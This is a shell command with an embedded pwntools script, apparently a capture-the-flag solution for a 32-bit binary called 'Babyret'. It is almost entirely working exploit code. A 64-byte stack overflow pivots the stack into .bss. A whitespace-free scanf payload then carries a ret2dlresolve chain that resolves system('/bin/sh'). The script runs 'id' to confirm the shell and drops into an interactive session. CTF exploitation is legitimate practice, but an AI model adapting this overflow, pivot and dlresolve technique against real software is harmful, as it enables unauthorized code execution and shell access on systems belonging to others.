cd /home/kali/ctf/Babyret
python3 <<'PYEOF'
from pwn import *
context(arch='i386', os='linux', log_level='debug')
elf = ELF('./pwn')

LEAVE_RET   = 0x804848b   # leave; ret
PLT0        = 0x8048310   # .plt[0] resolver stub
SCANF_BSS   = 0x804A060   # scanf("%s", 0x804A060) writes here (fixed)
PIVOT       = 0x804A900   # stack pivot target (high in .bss, room for resolver stack)
DL_DATA     = 0x804A940   # ret2dlresolve payload location

# ---- stage 1: overflow -> pivot stack directly to PIVOT ----
# buf at [ebp-0x2a] (42 bytes); read(0,buf,0x40)
# 42 pad + saved_ebp(=PIVOT) + ret(=leave;ret)
stage1 = b'A'*42 + p32(PIVOT) + p32(LEAVE_RET) + b'B'*14
assert len(stage1) == 64

# ---- stage 2: scanf("%s") -> whitespace-free chain + ret2dlresolve payload ----
# scanf writes a single contiguous string starting at SCANF_BSS.
# We fill padding up to PIVOT, put the dlresolve trigger chain there, then the payload.
dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'], data_addr=DL_DATA)
binsh = dl.data_addr + dl.payload.index(b'/bin/sh')

chain = p32(0)               # dummy ebp (popped by leave;ret)
chain += p32(PLT0)           # resolver stub
chain += p32(dl.reloc_index) # fake relocation index
chain += p32(0xdeadbeef)     # system's return address
chain += p32(binsh)          # arg: "/bin/sh"

stage2  = b'A' * (PIVOT - SCANF_BSS)      # 0x804a060 .. 0x804a900
stage2 += chain                            # at PIVOT
stage2 += b'A' * (DL_DATA - PIVOT - len(chain))
stage2 += dl.payload                       # at DL_DATA

bad = [hex(b) for b in stage2 if b in b' \t\n\v\f\r']
assert not bad, f"stage2 has whitespace bytes: {bad}"

log.info("dl.data_addr   = %#x" % dl.data_addr)
log.info("dl.reloc_index = %#x" % dl.reloc_index)
log.info("binsh          = %#x" % binsh)
log.info("stage2 len     = %#x" % len(stage2))

io = process('./pwn')
io.send(stage1)                 # overflow + pivot to PIVOT
sleep(0.1)
io.sendline(stage2)             # scanf writes chain+payload, leave;ret pivots, dlresolve -> system
sleep(0.3)
io.sendline(b'echo PWNED_$(id -u); id; uname -a')
io.interactive()
PYEOF
